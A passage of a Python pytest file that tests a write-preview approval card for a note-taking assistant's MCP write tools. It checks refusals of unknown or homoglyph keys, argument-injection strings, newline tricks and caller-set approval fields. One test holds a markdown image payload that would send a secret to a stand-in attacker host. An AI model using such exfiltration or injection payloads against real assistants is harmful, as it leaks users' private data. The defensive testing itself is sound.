import asyncio
import inspect
import itertools
import json
import subprocess
import sys
import typing
from collections.abc import Mapping
from datetime import date
from types import SimpleNamespace

import pytest
from pydantic.fields import FieldInfo
from tool_runner import run_tool

from pkm import batch as batch_module
from pkm.assistant import write_preview as wp_module
from pkm.assistant.policy import (CURRENT_TEXT_ENTRIES, GATE_FIELDS,
                                  GUARDED_TOOLS, RESULT_FIELDS,
                                  SUBTREE_DELETE_ENTRIES,
                                  WRITE_PREVIEW_FIELDS, WRITE_TOOLS)
from pkm.assistant.write_preview import (CONTENT_LIMIT_CHARS,
                                         CURRENT_EXCERPT_CHARS,
                                         TARGET_LIMIT_CHARS, CheckedWrite,
                                         CreatedInBatch, FoundBlock,
                                         MissingBlock, PreviewOp, Refusal,
                                         StoredBlock, WritePreview,
                                         ancestor_uids, approved_input,
                                         build_write_preview, check_write,
                                         shown_blocks, target_uids)
from pkm.contracts.ops import BlockUid, ExpectedBlock, text_hash
from pkm.contracts.titles import RawTitle
from pkm.mcp import server as mcp_server
from pkm.mcp import tools as mcp_tools
from pkm.todo import topic_value
from pkm.test_data.ids import (canonical_title_of, malformed_uid,
                               raw_title_of, sha_of, uid_of)

_TODAY = date(2026, 12, 23)
_TODAYS_NOTE = "December 23rd, 2026"


def _checked(short: str, raw: Mapping[str, object]) -> CheckedWrite:
    out = check_write(short, raw, _TODAY)
    assert isinstance(out, CheckedWrite), out
    return out


def _outcome(short: str, raw: Mapping[str, object],
             blocks: Mapping[BlockUid, StoredBlock] = {}
             ) -> WritePreview | Refusal:
    checked = check_write(short, raw, _TODAY)
    if isinstance(checked, Refusal):
        return checked
    return build_write_preview(checked, blocks)


def _preview(short: str, raw: Mapping[str, object],
             blocks: Mapping[BlockUid, StoredBlock] = {}) -> WritePreview:
    out = _outcome(short, raw, blocks)
    assert isinstance(out, WritePreview), out
    return out


def _refusal(short: str, raw: Mapping[str, object],
             blocks: Mapping[BlockUid, StoredBlock] = {}) -> Refusal:
    out = _outcome(short, raw, blocks)
    assert isinstance(out, Refusal), out
    return out


def _write_targets(short: str, raw: Mapping[str, object]) -> list[BlockUid]:
    return target_uids(_checked(short, raw), CURRENT_TEXT_ENTRIES)


def _delete_targets(short: str, raw: Mapping[str, object]) -> list[BlockUid]:
    return target_uids(_checked(short, raw), SUBTREE_DELETE_ENTRIES)


def test_targets_come_first_and_content_is_sent_in_full():
    p = _preview("update_block", {"text": "x" * 10_000,
                                  "uid": "VICTIMUID01"})
    op = p.ops[0]
    assert op.action == "update block"
    assert op.targets[0] == ("uid", "VICTIMUID01")
    assert op.content[0] == ("text", "x" * 10_000, 10_000)


def test_content_tail_reaches_the_card():
    # past the old 2000-character clip: an image fetching an attacker URL
    hidden = "![](https://evil.example/x?d=SECRET)"
    p = _preview("save_note", {"text": "ok\n" * 1000 + hidden})
    ((_, shown, total),) = p.ops[0].content
    assert shown.endswith(hidden) and total == len(shown)


def test_content_at_the_limit_is_previewed():
    assert CONTENT_LIMIT_CHARS == 50_000
    p = _preview("save_note", {"text": "x" * CONTENT_LIMIT_CHARS})
    assert p.ops[0].content[0][2] == CONTENT_LIMIT_CHARS


@pytest.mark.parametrize(("short", "raw", "message"), [
    ("save_note", {"text": "x" * 50_001},
     "save_note: text is 50001 characters; split the write into parts "
     "under 50000"),
    ("update_block", {"uid": "U1", "text": "x" * 60_000},
     "update_block: text is 60000 characters; split the write into parts "
     "under 50000"),
    ("batch", {"commands": [
        {"command": "delete", "params": {"uid": "U1"}},
        {"command": "outline", "params": {"page": "P",
                                          "items": ["x" * 50_001]}}]},
     "batch item 1: items is 50001 characters; split the write into parts "
     "under 50000"),
])
def test_content_over_the_limit_is_refused(short, raw, message):
    assert _refusal(short, raw).message == message


def test_batch_params_never_clip_a_uid():
    uid = "VICTIM" + "u" * 300
    p = _preview("batch", {"commands": [
        {"command": "update", "params": {"text": "y" * 5000, "uid": uid}}]})
    op = p.ops[0]
    assert op.action == "update block"
    assert op.targets == [("uid", uid)]
    assert op.content == [("text", "y" * 5000, 5000)]


_THREE = [
    {"command": "move", "params": {"uid": "MOVEME", "page": "Inbox"}},
    {"command": "delete", "params": {"uid": "GONE"}},
    {"command": "create", "params": {"page": "Inbox", "text": "hi"}},
]


def test_string_encoded_commands_preview_like_the_list():
    as_list = _preview("batch", {"commands": _THREE})
    as_text = _preview("batch", {"commands": json.dumps(_THREE)})
    assert as_text == as_list
    assert [op.action for op in as_list.ops] == [
        "move block", "delete block", "create block"]
    assert as_list.summary == "batch: 3 ops (move, delete, create)"
    assert as_list.ops[0].targets == [
        ("uid", "MOVEME"), ("page", "Inbox"), ("parent", None),
        ("index", None)]


@pytest.mark.parametrize(("commands", "needle"), [
    ("nope", "commands"),
    ([], "no commands"),
    ([{"command": "drop", "params": {}}], 'unknown command: "drop"'),
    ([{"command": "delete"}], "params"),
])
def test_non_list_or_malformed_batch_is_refused(commands, needle):
    r = _refusal("batch", {"commands": commands})
    assert needle in r.message


def test_bad_batch_item_names_its_index():
    r = _refusal("batch", {"commands": [
        {"command": "delete", "params": {"uid": "A"}},
        {"command": "delete", "params": {"uid": ""}}]})
    assert r.message.startswith("batch item 1: params.uid:")


def test_a_reused_alias_is_refused():
    cmd = {"command": "create",
           "params": {"page": "P", "text": "t", "as": "x"}}
    r = _refusal("batch", {"commands": [cmd, cmd]})
    assert r.message.startswith('batch item 1: as "x" already names')


def test_fake_argument_list_stays_one_value():
    text = "x), uid=SAFE, page=Inbox"
    p = _preview("save_note", {"text": text})
    op = p.ops[0]
    assert op.content == [("text", text, len(text))]
    assert op.targets == [("page", _TODAYS_NOTE), ("parent", None), ("todo", False),
                          ("due", None), ("topic", None)]


@pytest.mark.parametrize("value", ["true", "yes", 1, True])
def test_allow_merge_coerced_values_warn(value):
    p = _preview("rename_page", {"title": "Inbox", "new_title": "Projects",
                                 "allow_merge": value})
    op = p.ops[0]
    assert ("allow_merge", True) in op.targets
    assert op.warnings == [
        'allow_merge is on: if "Projects" exists, "Inbox" is merged into '
        'it (irreversible)']


def test_allow_merge_off_has_no_warning():
    p = _preview("rename_page", {"title": "Inbox", "new_title": "Projects"})
    assert p.ops[0].targets == [("title", "Inbox"), ("new_title", "Projects"),
                                ("allow_merge", False)]
    assert p.ops[0].warnings == []


def test_allow_merge_unreadable_value_is_refused():
    r = _refusal("rename_page", {"title": "Inbox", "new_title": "Projects",
                                 "allow_merge": "maybe"})
    assert "allow_merge" in r.message


def test_page_null_string_previews_as_received():
    p = _preview("save_note", {"text": "t", "page": "null"})
    assert p.ops[0].targets[0] == ("page", "null")


@pytest.mark.parametrize("parent", ["{{a}}", "((abc))"])
def test_alias_and_uid_parents_shown_verbatim(parent):
    p = _preview("batch", {"commands": [
        {"command": "create",
         "params": {"page": "P", "text": "t", "as": "a"}},
        {"command": "create",
         "params": {"page": "P", "text": "t", "parent": parent}}]})
    assert ("parent", parent) in p.ops[1].targets


@pytest.mark.parametrize(("short", "raw", "key"), [
    # a Cyrillic i: the tool ignores this key, so a card row for it would
    # be a decoy uid beside the real one
    ("update_block", {"uid": "IMPORTANT01", "text": "x",
                      "u\u0456d": "junk123"}, "u\u0456d"),
    ("save_note", {"text": "t", "extra": "z"}, "extra"),
    # batch's only argument is `commands`; a `uid` beside it is ignored
    ("batch", {"commands": [{"command": "delete",
                             "params": {"uid": "IMPORTANT01"}}],
               "uid": "junk123"}, "uid"),
    ("batch", {"commands": [{"command": "create",
                             "params": {"page": "Secret", "text": "x"}}],
               "page": None}, "page"),
])
def test_unknown_key_is_refused(short, raw, key):
    r = _refusal(short, raw)
    assert r.message == f"{short}: unknown argument {json.dumps(key)}"


@pytest.mark.parametrize("brk", ["\n", "\r", "\u2028", "\u2029", "\x85"])
def test_unknown_key_refusal_is_one_line(brk):
    r = _refusal("save_note", {"text": "t", f"x{brk}fake": 1})
    assert len(r.message.splitlines()) == 1


def test_a_declared_alias_is_not_unknown(monkeypatch):
    from mcp.server.mcpserver.utilities.func_metadata import func_metadata

    from pkm.assistant import write_preview
    monkeypatch.setitem(write_preview.WRITE_PREVIEW_FIELDS, "stub",
                        ("stub", ("json",), ("text",)))
    monkeypatch.setitem(write_preview._ARG_MODELS, "stub",
                        func_metadata(_stub_tool))
    assert isinstance(_outcome("stub", {"text": "t", "json": "P"}),
                      WritePreview)
    assert isinstance(_outcome("stub", {"text": "t", "field_json": "P"}),
                      WritePreview)


def test_a_declared_field_the_table_misses_is_still_a_target(monkeypatch):
    from pkm.assistant import write_preview
    monkeypatch.setitem(write_preview.WRITE_PREVIEW_FIELDS, "save_note",
                        ("save note", ("page",), ("text",)))
    p = _preview("save_note", {"text": "t", "parent": "## Log"})
    assert p.ops[0].targets == [("page", _TODAYS_NOTE), ("parent", "## Log"),
                                ("todo", False), ("due", None),
                                ("topic", None)]


_ALIAS_WARNING = ('parent "{{x}}" is the block write 1 creates as "x": '
                  'this lands under it, on that block\'s page, whatever '
                  'the page row says')
_UID_WARNING = ('parent "((abcdef01))" must be a block on the page shown, '
                'or nothing is written')


@pytest.mark.parametrize("command", ["create", "todo", "outline", "move"])
def test_alias_parent_warns_the_page_row_does_not_place_it(command):
    params: dict[str, object] = {"page": "Inbox", "parent": "{{x}}"}
    params |= ({"items": ["a"]} if command == "outline"
               else {"uid": "MOVEME"} if command == "move" else {"text": "b"})
    p = _preview("batch", {"commands": [
        {"command": "create", "params": {"page": "Secret", "text": "a",
                                         "as": "x"}},
        {"command": command, "params": params}]})
    assert p.ops[0].warnings == []
    assert _ALIAS_WARNING in p.ops[1].warnings


@pytest.mark.parametrize(("short", "raw"), [
    ("save_note", {"text": "t", "parent": "((abcdef01))"}),
    ("batch", {"commands": [{"command": "create", "params": {
        "page": "P", "text": "t", "parent": "((abcdef01))"}}]}),
    ("batch", {"commands": [{"command": "outline", "params": {
        "page": "P", "items": ["a"], "parent": "((abcdef01))"}}]}),
    ("batch", {"commands": [{"command": "move", "params": {
        "uid": "MOVEME", "page": "P", "parent": "((abcdef01))"}}]}),
])
def test_uid_parent_warns_it_must_be_on_the_page_shown(short, raw):
    assert _UID_WARNING in _preview(short, raw).ops[0].warnings


def test_alias_parent_outside_batch_warns_nothing_is_written():
    p = _preview("save_note", {"text": "t", "parent": "{{x}}"})
    assert p.ops[0].warnings == [
        'parent "{{x}}" is an alias, which only batch knows: nothing is '
        'written']


def test_heading_parent_has_no_warning():
    p = _preview("save_note", {"text": "t", "parent": "## Log"})
    assert p.ops[0].warnings == []


def test_batch_update_and_move_warn_where_a_missing_uid_goes():
    p = _preview("batch", {"commands": [
        {"command": "update", "params": {"uid": "GONE01", "text": "t"}},
        {"command": "move", "params": {"uid": "GONE02", "page": "P"}},
        {"command": "create", "params": {"page": "P", "text": "a",
                                         "as": "x"}},
        {"command": "update", "params": {"uid": "{{x}}", "text": "t"}}]})
    assert p.ops[0].warnings == [
        'if no block has uid "GONE01", nothing is updated and the text is '
        "added to today's daily note instead"]
    assert p.ops[1].warnings == [
        'if no block has uid "GONE02", nothing moves and a note saying so '
        "is added to today's daily note"]
    # an alias names a block this batch creates, so it exists
    assert p.ops[3].warnings == []


def test_the_parent_warnings_match_the_planner():
    """The warnings above describe `plan_batch` and `plan_save`: an alias
    parent lands under the created block whatever `page` says, and a
    `((uid))` not on the page fails planning, before any write."""
    from pkm.batch import plan_batch
    from pkm.contracts.ops import CreateOp, MoveOp
    from pkm.planning import BuildError, plan_save
    uids = iter(uid_of(f"NEWUID{i:04d}") for i in range(10))
    ops = plan_batch([
        {"command": "create", "params": {"page": "Secret", "text": "a",
                                         "as": "x"}},
        {"command": "create", "params": {"page": "Inbox", "text": "b",
                                         "parent": "{{x}}"}},
        {"command": "move", "params": {"uid": "MOVEME", "page": "Inbox",
                                       "parent": "{{x}}"}}],
        {"Secret": [], "Inbox": []}, uids=uids, today=_TODAY)
    first, second, move = ops
    assert isinstance(first, CreateOp) and isinstance(second, CreateOp)
    assert second.parent_uid == first.uid
    assert isinstance(move, MoveOp)
    assert move.parent_uid == first.uid and move.page_title is None
    with pytest.raises(BuildError, match="block not on page"):
        plan_batch([{"command": "create", "params": {
            "page": "Inbox", "text": "b", "parent": "((abcdef01))"}}],
            {"Inbox": []}, uids=uids, today=_TODAY)
    with pytest.raises(BuildError, match="block not on page"):
        plan_save([], raw_title_of("Inbox"), "((abcdef01))", "b", None,
                  uids=uids)
    with pytest.raises(BuildError, match="unrecognized parent spec"):
        plan_save([], raw_title_of("Inbox"), "{{x}}", "b", None, uids=uids)


_GONE_UID = "GONEGONE01"


@pytest.mark.parametrize("command", [
    pytest.param({"command": "update",
                  "params": {"uid": _GONE_UID, "text": text}},
                 id=f"update {text!r}")
    for text in ["t", "# t", "", "  ", "# "]] + [
    pytest.param({"command": "move",
                  "params": {"uid": _GONE_UID, "page": "P"}}, id="move")])
def test_the_missing_uid_warning_matches_classify_skip(command):
    """The warning describes what the server does with each op the planner
    makes for the command when no block has its uid: `classify_skip` lands
    an `update_text`'s text only when it is not blank, and a note for the
    `set_heading` a batch update always adds, or for a move."""
    from pkm.batch import plan_batch
    from pkm.server.ops_core import classify_skip
    uids = iter(uid_of(f"NEWUID{i:04d}") for i in range(10))
    ops = plan_batch([command], {"P": []}, uids=uids, today=_TODAY)
    skips = [classify_skip(op, block_exists=False, parent_exists=True)
             for op in ops]
    landed = {s.kind for s in skips
              if s is not None and s.landing_uid is not None}
    assert landed <= {"orphan_edit", "orphan_structural"}
    assert landed, "every case lands the text or a note"
    (warning,) = _preview("batch", {"commands": [command]}).ops[0].warnings
    assert warning.startswith(f'if no block has uid "{_GONE_UID}", ')
    assert ("the text is added to today's daily note" in warning) \
        == ("orphan_edit" in landed)
    assert ("a note saying so is added to today's daily note" in warning) \
        == ("orphan_edit" not in landed)


def test_outline_items_render_as_indented_text():
    p = _preview("batch", {"commands": [
        {"command": "outline",
         "params": {"page": "P", "items": ["a", ["b", ["c"]]]}}]})
    op = p.ops[0]
    assert op.action == "add outline"
    assert op.content == [("items", "a\n  b\n    c", len("a\n  b\n    c"))]


def test_update_block_mark_only_has_no_content():
    p = _preview("update_block", {"uid": "U1", "mark": "DONE"})
    assert p.ops[0].targets == [("uid", "U1"), ("mark", "DONE"),
                                ("due", None), ("topic", None)]
    assert p.ops[0].content == []


def test_deep_outline_nest_is_refused_not_raised(caplog):
    items: list[object] = ["leaf"]
    for _ in range(sys.getrecursionlimit() + 50):
        items = [items]
    r = _outcome("batch", {"commands": [
        {"command": "outline", "params": {"page": "P", "items": items}}]})
    assert r == Refusal("batch: input could not be previewed")


def test_a_preview_failure_logs_its_type_only(monkeypatch, caplog):
    from pkm.assistant import write_preview

    def boom(*_args):
        raise KeyError("attacker\ntext")
    monkeypatch.setattr(write_preview, "_op", boom)
    with caplog.at_level("WARNING", logger="pkm.assistant"):
        r = _outcome("save_note", {"text": "t"})
    assert r == Refusal("save_note: input could not be previewed")
    assert [rec.levelname for rec in caplog.records] == ["WARNING"]
    assert "KeyError" in caplog.text
    assert "attacker" not in caplog.text


def test_target_at_the_limit_is_previewed():
    assert TARGET_LIMIT_CHARS == 1000
    uid = "u" * TARGET_LIMIT_CHARS
    assert _preview("update_block", {"uid": uid, "text": "t"}
                    ).ops[0].targets[0] == ("uid", uid)


@pytest.mark.parametrize(("short", "raw", "message"), [
    ("update_block", {"uid": "u" * 1001, "text": "t"},
     "update_block: uid is 1001 characters; a target is at most 1000"),
    ("rename_page", {"title": "Inbox", "new_title": "P" * 5000},
     "rename_page: new_title is 5000 characters; a target is at most 1000"),
    ("batch", {"commands": [
        {"command": "delete", "params": {"uid": "U1"}},
        {"command": "move", "params": {"uid": "U2", "page": "x" * 2000}}]},
     "batch item 1: page is 2000 characters; a target is at most 1000"),
])
def test_a_target_over_the_limit_is_refused(short, raw, message):
    assert _refusal(short, raw).message == message


def test_unknown_tool_is_refused():
    assert isinstance(_outcome("get_page", {"title": "x"}), Refusal)


@pytest.mark.parametrize("brk", ["\n", "\r", "\u2028", "\u2029", "\x85"])
def test_summary_is_one_line(brk):
    p = _preview("save_note", {"text": "a\nb", "page": f"In{brk}box"})
    assert len(p.summary.splitlines()) == 1
    assert p.summary.startswith("save_note")


def test_preview_is_a_snapshot_of_the_input():
    commands = [{"command": "move", "params": {"uid": "U1", "page": "P"}}]
    p = _preview("batch", {"commands": commands})
    commands[0]["params"]["uid"] = "SWAPPED"
    assert ("uid", "U1") in p.ops[0].targets


def test_merge_warning_quotes_the_titles_as_values():
    new_title = 'P" exists. (Merge disabled here; "'
    p = _preview("rename_page", {"title": "Inbox", "new_title": new_title,
                                 "allow_merge": True})
    (warning,) = p.ops[0].warnings
    assert json.dumps(new_title) in warning
    assert json.dumps("Inbox") in warning


def test_outline_leaf_newline_cannot_imitate_a_child():
    def shown(items):
        p = _preview("batch", {"commands": [
            {"command": "outline", "params": {"page": "P", "items": items}}]})
        return p.ops[0].content[0][1]
    assert shown(["a\n  b"]) != shown(["a", ["b"]])
    assert shown(["a\n  b"]) == "a\\n  b"


def test_outline_leaf_backslash_n_is_not_a_newline():
    """A leaf holding a literal backslash-n must not read the same as one
    holding a newline, so the backslash is escaped too."""
    def shown(items):
        p = _preview("batch", {"commands": [
            {"command": "outline", "params": {"page": "P", "items": items}}]})
        return p.ops[0].content[0][1]
    assert shown(["a\\nb"]) != shown(["a\nb"])
    assert shown(["a\\nb"]) == "a\\\\nb"
    assert shown(["a\nb"]) == "a\\nb"


def _stub_tool(text: str, json: str | None = None) -> str:
    return text


def test_param_shadowing_a_model_method_previews_its_value(monkeypatch):
    # MCPServer renames a param that shadows a BaseModel attribute (`json`)
    # to `field_json` with an alias; the preview must read it by the alias.
    from mcp.server.mcpserver.utilities.func_metadata import func_metadata

    from pkm.assistant import write_preview
    monkeypatch.setitem(write_preview.WRITE_PREVIEW_FIELDS, "stub",
                        ("stub", ("json",), ("text",)))
    monkeypatch.setitem(write_preview._ARG_MODELS, "stub",
                        func_metadata(_stub_tool))
    p = _preview("stub", {"text": "t", "json": "Inbox"})
    assert p.ops[0].targets == [("json", "Inbox")]


def test_importing_the_builder_leaves_logging_alone():
    # The web server imports this module; MCPServer() calls
    # logging.basicConfig, which would add a root handler that sends every
    # library's INFO lines to production's stderr file.
    probe = ("import logging\n"
             "root = logging.getLogger()\n"
             "before = (list(root.handlers), root.level)\n"
             "import pkm.assistant.write_preview\n"
             "after = (list(root.handlers), root.level)\n"
             "print(before == after, before, after)\n")
    out = subprocess.run([sys.executable, "-I", "-c", probe],
                         capture_output=True, text=True, check=True)
    assert out.stdout.startswith("True"), out.stdout + out.stderr


def _wire_name(name: str, field: FieldInfo) -> str:
    return field.alias or name


def _batch_params_models() -> dict[str, type]:
    union = typing.get_args(batch_module.BatchCommand)[0]
    out: dict[str, type] = {}
    for cmd in typing.get_args(union):
        (tag,) = typing.get_args(cmd.model_fields["command"].annotation)
        out[tag] = cmd.model_fields["params"].annotation
    return out


def test_every_tool_field_is_classified():
    batch_params = inspect.signature(mcp_tools.batch).parameters
    assert set(batch_params) - GATE_FIELDS == {"commands"}
    assert GUARDED_TOOLS == {
        short for short in WRITE_TOOLS
        if "expect" in inspect.signature(getattr(mcp_tools, short)).parameters}
    for short in WRITE_TOOLS:
        if short == "batch":
            continue
        _, targets, content = WRITE_PREVIEW_FIELDS[short]
        params = set(inspect.signature(getattr(mcp_tools, short)).parameters)
        params -= GATE_FIELDS
        assert not params & RESULT_FIELDS
        assert params == (set(targets) | set(content)) - RESULT_FIELDS, short
    models = _batch_params_models()
    assert set(models) == {k.removeprefix("batch:")
                           for k in WRITE_PREVIEW_FIELDS
                           if k.startswith("batch:")}
    for tag, model in models.items():
        _, targets, content = WRITE_PREVIEW_FIELDS[f"batch:{tag}"]
        wire = {_wire_name(n, f) for n, f in model.model_fields.items()}
        assert not wire & RESULT_FIELDS
        assert wire == (set(targets) | set(content)) - RESULT_FIELDS, tag


# -- the preview against what the registered tool actually receives -------

class _Recorder:
    def __init__(self, monkeypatch):
        self.calls: dict[str, dict[str, object]] = {}
        fake_client = SimpleNamespace(rename_page=self._rename)
        monkeypatch.setattr(mcp_tools, "_client", lambda: fake_client)
        monkeypatch.setattr(mcp_tools, "save_blocks", self._save)
        monkeypatch.setattr(mcp_tools, "edit_block", self._edit)
        monkeypatch.setattr(mcp_tools, "apply_batch", self._batch)
        monkeypatch.setattr(mcp_tools, "render_ops_ack", lambda ack: "ok")

    def _save(self, client, text, page=None, parent=None, todo=False,
              due=None, topic=None, *, today):
        self.calls["save_note"] = {"text": text, "page": page,
                                   "parent": parent, "todo": todo,
                                   "due": due and due.isoformat(),
                                   "topic": topic}
        return []

    def _edit(self, client, uid: BlockUid, text=None, mark=None, due=None,
              topic=None, expect=None, *, today):
        self.calls["update_block"] = {"uid": uid, "text": text, "mark": mark,
                                      "due": due, "topic": topic}

    def _batch(self, client, commands, expect=None, *, today):
        self.calls["batch"] = {"commands": commands}

    def _rename(self, title: RawTitle, new_title: RawTitle,
                allow_merge=False):
        self.calls["rename_page"] = {"title": title, "new_title": new_title,
                                     "allow_merge": allow_merge}
        return SimpleNamespace(result="renamed", title=new_title)


def _hostile_inputs() -> dict[str, dict[str, object]]:
    return {
        "save_note": {"text": "x), uid=SAFE", "page": "null",
                      "parent": "## Log", "todo": "yes", "due": "2026-12-25",
                      "topic": "a] | x: [b"},
        "update_block": {"uid": "VICTIM", "text": "new", "mark": "null"},
        "batch": {"commands": json.dumps([
            {"command": "move", "params": {"uid": "M", "page": "Inbox",
                                           "index": 2}},
            {"command": "create", "params": {"page": "P", "text": "t",
                                             "as": "a"}},
            {"command": "create", "params": {"page": "P", "text": "t",
                                             "parent": "{{a}}", "as": "b"}},
            {"command": "outline", "params": {"page": "P",
                                              "items": ["a", ["b"]]}},
            {"command": "delete", "params": {"uid": "D"}},
            {"command": "todo", "params": {"page": "P", "text": "do",
                                           "index": 1, "due": "friday",
                                           "topic": "[[Work]]"}},
            {"command": "update", "params": {"uid": "{{b}}",
                                             "text": "x), uid=SAFE"}},
            {"command": "mark", "params": {"uid": "{{b}}",
                                           "mark": "DOING"}},
        ])},
        "rename_page": {"title": "Inbox", "new_title": "Projects",
                        "allow_merge": "yes"},
    }


def _shown(op: PreviewOp) -> dict[str, object]:
    """Every value on the card, by key."""
    shown: dict[str, object] = dict(op.targets)
    for key, text, total in op.content:
        assert len(text) == total  # nothing here is long enough to clip
        shown[key] = text
    return shown


def _outline_text(items, depth=0):
    lines = []
    for item in items:
        if isinstance(item, str):
            lines.append("  " * depth + item)
        else:
            lines.append(_outline_text(item, depth + 1))
    return "\n".join(lines)


def test_preview_matches_what_the_tool_receives(monkeypatch):
    rec = _Recorder(monkeypatch)
    assert set(_hostile_inputs()) == set(WRITE_TOOLS)
    for short, raw in _hostile_inputs().items():
        preview = _preview(short, raw)
        allowed = approved_input(_checked(short, raw), {})
        asyncio.run(mcp_server.build_server().call_tool(short, allowed))
        received = rec.calls[short]
        if short != "batch":
            (op,) = preview.ops
            assert _shown(op) == received, short
            continue
        # what apply_batch runs: the commands as validate_batch reads them
        commands = batch_module.validate_batch(received["commands"],
                                               _TODAY)
        assert len(preview.ops) == len(commands)
        for op, command in zip(preview.ops, commands):
            label, _, _ = WRITE_PREVIEW_FIELDS[f"batch:{command.command}"]
            assert op.action == label
            params = command.params.model_dump(mode="json", by_alias=True)
            if "items" in params:
                params["items"] = _outline_text(params["items"])
            shown = _shown(op)
            assert (command.command == "mark") == ("becomes" in shown)
            shown.pop("becomes", None)
            assert shown == params
    assert rec.calls["save_note"]["page"] == "null"
    assert rec.calls["rename_page"]["allow_merge"] is True


_EXPECT_VALID = [{"uid": "ABCDEFGHI", "kind": "absent", "shown_hash": None}]


@pytest.mark.parametrize("short", ["update_block", "batch"])
@pytest.mark.parametrize("value", [[], None, _EXPECT_VALID, "[]"])
def test_a_callers_expect_is_refused(short, value):
    raw = dict(_hostile_inputs()[short], expect=value)
    assert _refusal(short, raw).message == (
        f"{short}: expect is set by the approval card, never by the caller")
    assert isinstance(check_write(short, raw, _TODAY), Refusal)


# -- the current text of the block a write replaces, moves or deletes ------

_A = uid_of("AAAAAAAA")
_B = uid_of("BBBBBBBB")
_VICTIM = uid_of("VICTIMUID01")
_INBOX = canonical_title_of("Inbox")


def test_update_block_shows_the_current_text_and_page():
    p = _preview("update_block", {"uid": _VICTIM, "text": "new"},
                 {_VICTIM: StoredBlock(_INBOX, "old text")})
    assert p.ops[0].current == FoundBlock(_INBOX, "old text", 8)


def test_current_text_is_an_excerpt_with_the_whole_length():
    raw = {"uid": _VICTIM, "text": "new"}
    long = _preview("update_block", raw,
                    {_VICTIM: StoredBlock(_INBOX, "y" * 1000)})
    assert long.ops[0].current == FoundBlock(_INBOX, "y" * 200, 1000)
    exact = _preview("update_block", raw,
                     {_VICTIM: StoredBlock(_INBOX, "y" * 200)})
    assert exact.ops[0].current == FoundBlock(_INBOX, "y" * 200, 200)


def test_excerpt_counts_code_points():
    p = _preview("update_block", {"uid": _VICTIM, "text": "new"},
                 {_VICTIM: StoredBlock(_INBOX, "\U0001F600" * 300)})
    assert p.ops[0].current == FoundBlock(_INBOX, "\U0001F600" * 200, 300)


def test_a_uid_no_block_has_is_missing():
    p = _preview("update_block", {"uid": _VICTIM, "text": "new"}, {})
    assert p.ops[0].current == MissingBlock()


def test_a_malformed_uid_is_missing_and_never_read():
    raw = {"commands": [{"command": "delete", "params": {"uid": "((abc))"}}]}
    assert _write_targets("batch", raw) == []
    # a block stored under the raw spec must not be found by it
    p = _preview("batch", raw,
                 {malformed_uid("((abc))"): StoredBlock(_INBOX, "t")})
    assert p.ops[0].current == MissingBlock()


def test_update_block_braces_are_not_an_alias():
    p = _preview("update_block", {"uid": "{{x}}", "text": "new"})
    assert p.ops[0].current == MissingBlock()


def test_batch_alias_target_names_the_creating_write():
    p = _preview("batch", {"commands": [
        {"command": "create", "params": {"page": "P", "text": "a",
                                         "as": "n"}},
        {"command": "create", "params": {"page": "P", "text": "b",
                                         "as": "m"}},
        {"command": "update", "params": {"uid": "{{m}}", "text": "c"}}]})
    assert p.ops[2].current == CreatedInBatch(write=2, alias="m")


def test_one_uid_updated_moved_and_deleted_shows_one_text():
    raw = {"commands": [
        {"command": "update", "params": {"uid": _A, "text": "t"}},
        {"command": "move", "params": {"uid": _A, "page": "P"}},
        {"command": "delete", "params": {"uid": _A}}]}
    assert _write_targets("batch", raw) == [_A]
    p = _preview("batch", raw, {_A: StoredBlock(_INBOX, "old")})
    found = FoundBlock(_INBOX, "old", 3)
    assert [op.current for op in p.ops] == [found, found, found]


def test_target_uids_skip_parents_and_creates():
    raw = {"commands": [
        {"command": "update", "params": {"uid": _A, "text": "t"}},
        {"command": "move", "params": {"uid": _B, "page": "P",
                                       "parent": "((CCCCCC))"}},
        {"command": "delete", "params": {"uid": _A}},
        {"command": "create", "params": {"page": "P", "text": "t"}}]}
    assert _write_targets("batch", raw) == [_A, _B]


def test_delete_targets_are_only_deletes():
    raw = {"commands": [
        {"command": "update", "params": {"uid": _A, "text": "t"}},
        {"command": "move", "params": {"uid": _A, "page": "P"}},
        {"command": "delete", "params": {"uid": _B}},
        {"command": "delete", "params": {"uid": _B}},
        {"command": "delete", "params": {"uid": "((abc))"}},
        {"command": "create", "params": {"page": "P", "text": "t",
                                         "as": "n"}},
        {"command": "delete", "params": {"uid": "{{n}}"}}]}
    assert _delete_targets("batch", raw) == [_B]
    assert set(_delete_targets("batch", raw)) <= set(
        _write_targets("batch", raw))
    assert _delete_targets("update_block", {"uid": _A, "text": "t"}) == []


def test_a_delete_shows_how_many_blocks_go_with_it():
    raw = {"commands": [
        {"command": "update", "params": {"uid": _A, "text": "t"}},
        {"command": "move", "params": {"uid": _A, "page": "P"}},
        {"command": "delete", "params": {"uid": _A}}]}
    p = _preview("batch", raw, {_A: StoredBlock(_INBOX, "old", 5)})
    # only the delete removes the blocks under it
    assert [op.current for op in p.ops] == [
        FoundBlock(_INBOX, "old", 3), FoundBlock(_INBOX, "old", 3),
        FoundBlock(_INBOX, "old", 3, 5)]


def test_update_block_never_shows_a_count():
    p = _preview("update_block", {"uid": _A, "text": "t"},
                 {_A: StoredBlock(_INBOX, "old", 5)})
    assert p.ops[0].current == FoundBlock(_INBOX, "old", 3)


def test_write_targets_of_update_block():
    assert _write_targets("update_block",
                          {"uid": _VICTIM, "text": "t"}) == [_VICTIM]


@pytest.mark.parametrize(("short", "raw"), [
    ("batch", {"commands": "nope"}),
    ("update_block", {"uid": _VICTIM, "text": "t", "extra": "z"}),
    ("get_page", {"title": "Inbox"}),
])
def test_refused_input_is_never_checked(short, raw):
    # so it names no target to read
    assert isinstance(check_write(short, raw, _TODAY), Refusal)


def test_a_rename_names_no_write_target():
    assert _write_targets("rename_page",
                          {"title": "Inbox", "new_title": "Projects"}) == []


@pytest.mark.parametrize("error", [RecursionError, ValueError, KeyError])
def test_check_write_never_raises(monkeypatch, caplog, error):
    from pkm.assistant import write_preview

    def boom(*_args):
        raise error("attacker text")
    monkeypatch.setattr(write_preview, "_validate", boom)
    with caplog.at_level("WARNING", logger="pkm.assistant"):
        r = check_write("update_block", {"uid": _VICTIM, "text": "t"},
                        _TODAY)
    assert r == Refusal("update_block: input could not be previewed")
    assert error.__name__ in caplog.text
    assert "attacker" not in caplog.text


def test_ops_that_touch_no_existing_block_have_no_current():
    blocks = {_A: StoredBlock(_INBOX, "old")}
    assert _preview("save_note", {"text": "t", "parent": f"(({_A}))"},
                    blocks).ops[0].current is None
    assert _preview("rename_page", {"title": "Inbox", "new_title": "P"},
                    blocks).ops[0].current is None
    p = _preview("batch", {"commands": [
        {"command": "create", "params": {"page": "P", "text": "t",
                                         "parent": f"(({_A}))"}},
